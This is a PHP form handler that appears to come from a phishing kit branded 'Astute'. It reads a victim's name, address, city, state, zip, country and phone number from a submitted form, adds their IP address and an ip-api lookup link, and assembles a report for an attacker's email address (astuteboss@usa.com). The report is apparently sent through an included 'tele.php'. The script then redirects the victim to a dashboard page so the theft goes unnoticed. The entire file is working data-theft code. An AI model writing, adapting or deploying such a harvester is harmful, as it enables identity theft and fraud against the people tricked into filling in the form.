<?php

     $IP = getenv("REMOTE_ADDR");
              

                $TO = "astuteboss@usa.com";
                ?>

                <?php
        {
            
			$name = $_POST['name'];
		$address = $_POST['address'];
        $city = $_POST['city'];
        	$state = $_POST['state'];
		$zip = $_POST['zip'];
        $country = $_POST['country'];
        $phonenumber = $_POST['phonenumber'];
		
		$MESSAGE="Users Verifi";
		$MESSAGE.="From Astute!\n";

		$MESSAGE.="[nameID]       :".$name."\n";
		$MESSAGE.="[Uaddress]       :".$address."\n";
        $MESSAGE.="[city]       :".$city."\n";
        $MESSAGE.="[state]       :".$state."\n";
		$MESSAGE.="[zip]       :".$zip."\n";
        $MESSAGE.="[Country]       :".$country."\n";
        $MESSAGE.="[PhoneNumber]       :".$phonenumber."\n";
		$MESSAGE.="[IP]             :'http://ip-api.com/$IP' $IP ";
		$MESSAGE.="---------- Astute---------";
			$MESSAGE = wordwrap($MESSAGE,70);
		include_once("tele.php");
	
	} 


	header("Location: dashboard.php");
	exit();
?>
